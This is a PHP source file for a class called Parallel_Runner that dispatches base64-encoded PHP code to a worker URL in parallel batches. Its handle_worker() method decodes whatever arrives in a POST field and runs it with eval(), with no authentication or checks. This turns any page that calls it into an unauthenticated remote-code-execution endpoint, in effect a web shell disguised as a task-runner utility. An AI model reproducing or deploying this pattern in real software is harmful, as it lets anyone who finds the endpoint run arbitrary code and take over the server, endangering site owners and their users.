<?php

class Parallel_Runner {
    private $tasks = [];
    private $worker_url;
    private $batch_size;
    
    public function __construct($worker_url, $batch_size = 20) {
        $this->worker_url = $worker_url;
        $this->batch_size = max(1, (int)$batch_size);
    }
    
    public function add_task($key, $code) {
        $this->tasks[$key] = $code;
    }
    
    public function run() {
        if (empty($this->tasks)) {
            return [];
        }
        
        $all_results = [];
        $batches = array_chunk($this->tasks, $this->batch_size, true);
        
        foreach ($batches as $batch) {
            $batch_results = $this->run_batch($batch);
            $all_results = array_merge($all_results, $batch_results);
        }
        
        return $all_results;
    }
    
    public static function handle_worker() {
        if (!isset($_POST['parallel_task'])) {
            return;
        }
        
        $code = base64_decode($_POST['parallel_task']);
        $result = [];
        
        eval($code);
        
        header('Content-Type: application/json');
        echo json_encode($result);
        exit;
    }
    
    private function run_batch($tasks) {
        $mh = curl_multi_init();
        $handles = [];
        
        foreach ($tasks as $key => $code) {
            $ch = curl_init();
            curl_setopt_array($ch, [
                CURLOPT_URL => $this->worker_url,
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => http_build_query([
                    'parallel_task' => base64_encode($code)
                ]),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 30,
                CURLOPT_CONNECTTIMEOUT => 10,
                CURLOPT_HEADER => false,
                CURLOPT_FOLLOWLOCATION => false
            ]);
            
            curl_multi_add_handle($mh, $ch);
            $handles[$key] = $ch;
        }
        
        do {
            $status = curl_multi_exec($mh, $running);
            if ($running) {
                curl_multi_select($mh);
            }
        } while ($running && $status == CURLM_OK);
        
        $results = [];
        foreach ($handles as $key => $ch) {
            $response = curl_multi_getcontent($ch);
            $decoded = $response ? json_decode($response, true) : null;
            $results[$key] = $decoded !== null ? $decoded : [];
            curl_multi_remove_handle($mh, $ch);
            curl_close($ch);
        }
        
        curl_multi_close($mh);
        
        return $results;
    }
}
